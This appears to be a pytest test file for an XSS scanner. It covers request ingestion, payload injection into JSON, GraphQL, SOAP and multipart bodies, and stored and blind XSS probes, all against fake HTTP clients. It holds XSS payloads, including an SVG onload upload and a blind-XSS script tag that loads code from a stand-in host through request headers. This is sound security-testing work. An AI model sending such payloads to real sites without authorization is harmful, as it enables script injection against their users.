"""Phase 3: ingestion formats, structured injector, stored trigger, blind drops."""

from __future__ import annotations

import asyncio
import base64
import json
from pathlib import Path
from typing import Any, Dict, List

import pytest

from xoxss.core.config import ScanConfig
from xoxss.injector import (
    apply_fuzz_marker,
    build_graphql_request,
    build_multipart,
    build_soap_envelope,
    set_json_path,
)
from xoxss.ingestion.har import parse_har_entries, targets_and_params
from xoxss.ingestion.request_parser import parse_raw_request
from xoxss.ingestion.spec_import import load_spec_entries, parse_openapi_spec, parse_postman_collection
from xoxss.scan.injection import InjectionPoint
from xoxss.scanner import XSSScanner
from xoxss.utils.console import Console


def _write(tmp_path: Path, name: str, content: str) -> Path:
    path = tmp_path / name
    path.write_text(content, encoding="utf-8")
    return path


def test_har_ingestion_targets_and_params(tmp_path: Path) -> None:
    har = {
        "log": {
            "entries": [
                {
                    "request": {
                        "method": "GET",
                        "url": "https://api.test/search?q=x&page=2",
                        "headers": [{"name": "Accept", "value": "application/json"}],
                        "postData": {"text": ""},
                    },
                    "response": {"status": 200, "content": {"mimeType": "application/json", "text": "{}"}},
                },
                {
                    "request": {
                        "method": "POST",
                        "url": "https://api.test/login",
                        "headers": [],
                        "postData": {"text": json.dumps({"user": "u", "nested": {"token": "t"}})},
                    },
                    "response": {
                        "status": 200,
                        "content": {
                            "mimeType": "text/html",
                            "encoding": "base64",
                            "text": base64.b64encode(b"<html>ok</html>").decode(),
                        },
                    },
                },
            ]
        }
    }
    path = _write(tmp_path, "cap.har", json.dumps(har))
    entries = list(parse_har_entries(path))
    assert len(entries) == 2
    assert entries[1]["response_text"] == "<html>ok</html>"
    targets, params = targets_and_params(entries)
    assert targets == ["https://api.test/"]
    assert {"q", "page", "user", "token"} <= set(params)


def test_har_size_cap(tmp_path: Path) -> None:
    path = _write(tmp_path, "big.har", "{}")
    with pytest.raises(ValueError):
        list(parse_har_entries(path, max_bytes=1))


def test_raw_request_parsing() -> None:
    raw = (
        "POST /login HTTP/1.1\r\n"
        "Host: example.test\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Cookie: session=abc\r\n"
        "\r\n"
        "user=bob&pass=x"
    )
    entry = parse_raw_request(raw)
    assert entry["method"] == "POST"
    assert entry["url"] == "https://example.test/login"
    assert entry["headers"]["Cookie"] == "session=abc"
    assert entry["body"] == "user=bob&pass=x"

    absolute = parse_raw_request("GET http://a.test/x HTTP/1.1\n\n")
    assert absolute["url"] == "http://a.test/x"

    with pytest.raises(ValueError):
        parse_raw_request("GET /no-host HTTP/1.1\n\n")


def test_openapi_and_postman_ingestion(tmp_path: Path) -> None:
    spec = {
        "openapi": "3.0.0",
        "servers": [{"url": "https://api.test/v1"}],
        "paths": {
            "/search": {
                "get": {
                    "parameters": [{"name": "q", "in": "query"}],
                    "responses": {"200": {"description": "ok"}},
                }
            },
            "/items": {
                "post": {
                    "requestBody": {
                        "content": {
                            "application/json": {
                                "schema": {
                                    "type": "object",
                                    "properties": {"title": {"type": "string"}},
                                }
                            }
                        }
                    },
                    "responses": {"200": {"description": "ok"}},
                }
            },
        },
    }
    entries = parse_openapi_spec(spec)
    urls = {e["url"] for e in entries}
    assert "https://api.test/v1/search" in urls
    assert "https://api.test/v1/items" in urls
    targets, params = targets_and_params(entries)
    assert targets == ["https://api.test/"]
    assert "title" in params

    collection = {
        "item": [
            {
                "name": "get user",
                "request": {
                    "method": "GET",
                    "url": {
                        "raw": "https://api.test/users?id=42",
                        "host": ["api", "test"],
                        "path": ["users"],
                        "query": [{"key": "id", "value": "42"}],
                    },
                },
            },
            {
                "name": "folder",
                "item": [
                    {
                        "name": "gql",
                        "request": {
                            "method": "POST",
                            "url": "https://api.test/graphql",
                            "body": {
                                "mode": "graphql",
                                "graphql": {"query": "query { me }", "variables": "{}"},
                            },
                        },
                    }
                ],
            },
        ]
    }
    postman_entries = parse_postman_collection(collection)
    purls = {e["url"] for e in postman_entries}
    assert "https://api.test/users?id=42" in purls
    assert "https://api.test/graphql" in purls

    spec_path = _write(tmp_path, "api.json", json.dumps(spec))
    loaded = load_spec_entries(spec_path, "openapi")
    assert {e["url"] for e in loaded} == urls


def test_injector_builders() -> None:
    assert apply_fuzz_marker("https://t.test/FUZZ/x?y=FUZZ", "<p>") == "https://t.test/<p>/x?y=<p>"

    body = set_json_path({"a": {"b": 1}}, "a.c.0", "PAYLOAD")
    assert body == {"a": {"b": 1, "c": ["PAYLOAD"]}}

    gql = build_graphql_request("query Q($v: String) { f(v: $v) }", payload="PWN", variable="v")
    assert gql["variables"] == {"v": "PWN"}

    envelope = build_soap_envelope(None, "<script>x</script>")
    assert "&lt;script&gt;" in envelope  # generic envelope escapes payload text

    template = (
        '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
        "<soap:Body><GetUser><id>1</id></GetUser></soap:Body></soap:Envelope>"
    )
    filled = build_soap_envelope(template, "PAYLOAD", element="id")
    assert "<id>PAYLOAD</id>" in filled

    with pytest.raises(ValueError):
        build_soap_envelope('<!DOCTYPE x [<!ENTITY e "boom">]><root/>', "x")

    multipart, content_type = build_multipart(
        {"comment": "hello"},
        {"file": ("evil.svg", b"<svg onload=alert(1)>", "image/svg+xml")},
    )
    assert b"evil.svg" in multipart
    assert b"<svg onload=alert(1)>" in multipart
    assert content_type.startswith("multipart/form-data; boundary=")


def _scanner(tmp_path: Path, **overrides: Any) -> XSSScanner:
    config_kwargs: Dict[str, Any] = dict(
        no_browser=True,
        no_resume=True,
        remote_payloads=False,
        payload_catalog=False,
        lazy_payloads=False,
        discover=False,
        crawl=False,
        dom=False,
        ast_analysis=False,
        check_libs=False,
        threads=1,
        concurrency=2,
        max_payloads=4,
        timeout=3,
        retries=0,
        state_dir=str(tmp_path / "state"),
        report_dir=str(tmp_path / "reports"),
    )
    config_kwargs.update(overrides)
    config = ScanConfig(target="http://127.0.0.1:9/", **config_kwargs)
    return XSSScanner(config.target, config, Console(quiet=True, log_file=None))


def test_stored_trigger_urls_come_first(tmp_path: Path) -> None:
    scanner = _scanner(
        tmp_path,
        stored=True,
        sxss_trigger_urls=["http://127.0.0.1:9/admin/comments", "https://other.test/x"],
    )
    point = InjectionPoint(
        url="http://127.0.0.1:9/submit",
        method="POST",
        param="comment",
        source="form",
        page_url="http://127.0.0.1:9/post/1",
    )
    pages = scanner._stored_candidate_pages(point)
    assert pages[0] == "http://127.0.0.1:9/admin/comments"
    assert "https://other.test/x" not in pages  # out of scope: filtered
    assert "http://127.0.0.1:9/post/1" in pages


class _RecordingHttp:
    def __init__(self) -> None:
        self.get_calls: List[tuple] = []

    async def get(self, url: str, **kwargs: Any) -> Any:
        self.get_calls.append((url, kwargs))

        class _R:
            error = None
            text = "ok"
            status = 200

        return _R()

    async def post(self, url: str, **kwargs: Any) -> Any:
        return await self.get(url, **kwargs)


class _GqlResp:
    def __init__(self, text: str, error: Any = None) -> None:
        self.text = text
        self.error = error
        self.status = 200

    def header(self, name: str, default: str = "") -> str:
        return "application/json" if name.lower() == "content-type" else default


class _GqlHttp:
    def __init__(self) -> None:
        self.posts: List[tuple] = []

    async def post(self, url: str, **kwargs: Any) -> _GqlResp:
        self.posts.append((url, kwargs))
        body = kwargs.get("json_body") or {}
        query = str(body.get("query") or "")
        if "__schema" in query:
            schema = {
                "types": [
                    {
                        "name": "Post",
                        "kind": "OBJECT",
                        "fields": [
                            {
                                "name": "description",
                                "args": [{"name": "input", "type": {"name": "String", "kind": "SCALAR"}}],
                                "type": {"name": "String", "kind": "SCALAR"},
                            }
                        ],
                    }
                ]
            }
            return _GqlResp(json.dumps({"data": {"__schema": schema}}))
        variables = body.get("variables") or {}
        reflected = next(iter(variables.values()), "")
        return _GqlResp(json.dumps({"data": {"title": reflected}}))

    async def get(self, url: str, **kwargs: Any) -> _GqlResp:
        return _GqlResp("<html>soap</html>")


def test_graphql_xss_delivery_reflection(tmp_path: Path) -> None:
    from xoxss.analysis.graphql_xss import GraphQLAnalyzer

    scanner = _scanner(tmp_path, graphql_xss=True)
    scanner.graphql_xss = GraphQLAnalyzer()  # type: ignore[assignment]
    fake = _GqlHttp()
    scanner.http = fake  # type: ignore[assignment]
    asyncio.run(scanner._run_graphql_xss("https://target.test/graphql"))
    assert fake.posts, "introspection/delivery POSTs were never sent"
    graphql_findings = [f for f in scanner.findings if f.kind.startswith("GraphQL")]
    graphql_leads = [f for f in scanner.leads if f.kind.startswith("GraphQL")]
    assert graphql_findings or graphql_leads, "reflected GraphQL payload produced no report entry"


class _SoapResp:
    def __init__(self, text: str) -> None:
        self.text = text
        self.error = None
        self.status = 200
        self.url = "https://target.test/service.asmx"

    def header(self, name: str, default: str = "") -> str:
        return "text/xml" if name.lower() == "content-type" else default


class _SoapHttp:
    def __init__(self) -> None:
        self.posts: List[tuple] = []

    async def get(self, url: str, **kwargs: Any) -> _SoapResp:
        return _SoapResp("<soap:Envelope><soap:Body><GetUserResponse/></soap:Body></soap:Envelope>")

    async def post(self, url: str, **kwargs: Any) -> _SoapResp:
        self.posts.append((url, kwargs))
        data = str(kwargs.get("data") or "")
        return _SoapResp(f"<soap:Envelope><soap:Body><result>{data}</result></soap:Body></soap:Envelope>")


def test_soap_probe_reflection(tmp_path: Path) -> None:
    scanner = _scanner(tmp_path, soap=True)
    fake = _SoapHttp()
    scanner.http = fake  # type: ignore[assignment]
    asyncio.run(scanner._run_soap_probe("https://target.test/service.asmx"))
    assert fake.posts, "SOAP envelope was never sent"
    soap_findings = [f for f in scanner.findings if f.kind.startswith("SOAP")]
    soap_leads = [f for f in scanner.leads if f.kind.startswith("SOAP")]
    assert soap_findings or soap_leads


def test_blind_header_auto_drop(tmp_path: Path) -> None:
    scanner = _scanner(tmp_path, blind="https://oob.test/cb")
    fake = _RecordingHttp()
    scanner.http = fake  # type: ignore[assignment]
    point = InjectionPoint(
        url="https://target.test/search",
        method="GET",
        param="q",
        source="query",
    )
    sent = asyncio.run(
        scanner._drop_blind_header_probes(point, "<script src=https://oob.test/cb?m=abc123></script>")
    )
    assert sent == 3
    header_names = [call[1]["headers"].keys() for call in fake.get_calls]
    flat = [name for keys in header_names for name in keys]
    assert flat == ["User-Agent", "Referer", "X-Forwarded-For"]
    for _url, kwargs in fake.get_calls:
        assert "oob.test/cb?m=abc123" in next(iter(kwargs["headers"].values()))
